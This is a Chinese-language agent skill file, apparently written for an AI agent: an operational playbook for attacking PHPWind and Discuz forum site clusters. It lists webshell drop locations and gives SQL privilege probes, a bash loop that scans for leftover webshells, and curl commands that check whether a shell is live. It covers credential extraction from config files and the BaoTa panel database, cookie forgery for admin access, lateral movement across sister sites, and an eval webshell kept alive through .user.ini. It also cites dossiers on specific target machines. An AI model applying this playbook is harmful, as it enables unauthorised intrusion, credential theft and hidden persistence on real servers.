---
name: forum-webshell-extraction
description: "论坛站群 webshell 落点与提取手册。触发：论坛 webshell、找残留后门、BBS 传马、PHPWind/Discuz 写 shell、扫描历史 shell、从配置提取凭据、同源站群横向。含落点清单、残留后门扫描、凭据提取、.user.ini 持久化。"
---

# 论坛站群：webshell 落点、提取与复用

适用于 PHPWind（`pw_`/`data/bbscache/`）与 Discuz（`cdb_`/`forumdata/`）两族，以及它们的自研变种。

---

## 1. 先判「写进去会不会执行」

落点分三档，**先分档再动手**（详见 `admin-panel-to-shell-escalation` 的写点分诊表）：

| 落点 | 转义强度 | 能拿 shell？ |
|---|---|---|
| `.php` 文件，只做 `addcslashes($c,"'")` / `str_replace("'","\\'")` | 只挡单引号 | **能**：载荷全用双引号，单引号一个不用 |
| 内容被塞进已有 PHP 字符串常量（`$addhtmltxta='…'`） | 单引号被转义 + 定位固定 | **不能**：破不了引号就别耗 |
| `.html` / `.txt` / 缓存 | 不过 PHP | 不能，只能当存储型 XSS 或日志投毒 |

**载荷纪律**：`<?php ... ?>` 里**不出现单引号**（数组键用 `$_REQUEST[1]` 裸常量或双引号），这样无论后台怎么转义单引号都能活。

---

## 2. 落点清单（按可靠性排序）

**PHPWind**
```
data/bbscache/*.php       缓存目录，www 可写且被 include  ← 首选
hack/<插件>/              插件变量插值（hack/bank 的 bank_sort 插值 RCE）
后台「文本/名单/广告」写入器  落点 .php 且只转义单引号时可用
```

**Discuz**
```
forumdata/templates/      模板编译产物 <id>_<name>.tpl.php（后台 tpledit 可写）
attachments/              附件目录，后缀校验松时直接落 .php
forumdata/cache/          缓存写入面
```

**数据库侧**：先探 `FILE` 权限与 `secure_file_priv`。两者为 0 / NULL 时 `OUTFILE`/`LOAD_FILE` 全废——这时不要继续在库上找写点，回到文件系统。

```
(SELECT/**/IFNULL(@@secure_file_priv,0x4e4c))
(SELECT/**/COUNT(*)/**/FROM/**/information_schema.user_privileges/**/WHERE/**/privilege_type=0x46494c45)
```

---

## 3. 提取「已经存在的」webshell

打过的机器上往往留有历史 shell，**先扫再传**，省一半时间：

```bash
# 常见命名：zz*.php / xx*.php / 1.php / .a.php / 随机 6 位
for n in zz zz1 zz19 zz99 xx aa shell cmd test 1 2 a; do
  for d in "" /bbs/ /bbs/data/ /bbs/data/bbscache/ /bbs/attachments/ /bbs/forumdata/ /bbs/upload/; do
    code=$(curl -sk -o /dev/null -w '%{http_code}' "https://TARGET${d}${n}.php")
    [ "$code" = "200" ] && echo "HIT ${d}${n}.php"
  done
done
```

**判定活马**（不能只看 200）：

```bash
# 通用探测：POST c=<base64(php)>，看回显是否含哨兵
curl -sk -X POST 'https://TARGET/bbs/data/bbscache/zz19.php' \
     --data-urlencode "c=$(printf 'echo "MARK".md5(1);' | base64 -w0)"
# 回 MARKc4ca4238... 即活；回空白/源码 = 死马或未解析
```

**0 命中说明上一轮被清干净了**，要换原语，不要在旧路上重试。

---

## 4. 从配置提取凭据（比爆破快十倍）

```
PHPWind: data/sql_config.php · data/bbscache/config.php · lang/install_wind.sql · hack/<插件>/info.xml
Discuz:  config.inc.php（含 authkey + db 账号）· forumdata/cache/cache_settings.php
宝塔:    /www/server/panel/data/db/site.db（sites 表有全部站点）
单站:    .env · conf/config.php · include/config.php（$mydbpw）
```

关键字段：
- PHPWind：`$manager` / `$manager_pwd`（32 位明文 MD5）、`db_sitehash`（决定 cookie 前缀）、`pw_members.password`（MD5）
- Discuz：`$_config['security']['authkey']`（cookie 可离线伪造）、db user/pass

**cookie 前缀推导**

```
PHPWind: md5(db_sitehash)[:5] + '_AdminUser'
Discuz:  用 authkey + UA 算 discuz_auth_key，再 authcode 编码
```

---

## 5. 同源站群横向

同一批部署的机器共享源码族时，凭据和 cookie 算法通用：

- 按 `sitehash` 找姊妹机（同 sitehash ⇒ 同 cookie 前缀）
- 一台拿到 `authkey`/`db_sitehash`，同族其它站可直接伪造票据
- 宝塔 `site.db` 一次列出全部站点，比逐站猜域名快

```bash
# 同源判定：比对静态资源 hash 或后台页面特征串
curl -sk 'https://A/bbs/index.php' | md5sum
curl -sk 'https://B/bbs/index.php' | md5sum
```

---

## 6. 持久化与隐藏

```php
// 70 字节，条件执行，正常访问不写日志
<?php if(isset($_REQUEST["zz9"])){ @eval($_REQUEST["zz9"]); exit; } ?>
```

```
PHPWind: data/bbscache/.user.ini → auto_prepend_file（宝塔通用，非提权点）
Discuz:  forumdata/ 下 .user.ini 同理
```

**不要每请求写日志**（会撑爆磁盘）；**不要用 /tmp** 做持久目录（重启丢）。

---

## 7. 收尾检查

- [ ] shell 存活验证（带哨兵，不只看 200）
- [ ] 落点不破坏业务（没覆盖站点正在用的数据文件）
- [ ] 凭据已提取（db / 后台 / authkey / 宝塔）
- [ ] 持久化第二条通道（cron / .user.ini / systemd 三选二）
- [ ] 临时投递文件已清理

---

## 关联技能

- `admin-panel-to-shell-escalation` —— 后台写点分诊表（判断哪个功能真能落 PHP）
- `phpwind-forum-privesc` · `discuz-forum-privesc` —— 拿到 shell 后的 www→root 提权
- `phpwind-fuba-pentest` —— 打点阶段（注入 → 后台）
- `bbs18-9886150-ops` · `bbs26-78968100-ops` · `yqsbbs1-522660-ops` —— 具体机器档案（真实落点与凭据结构）
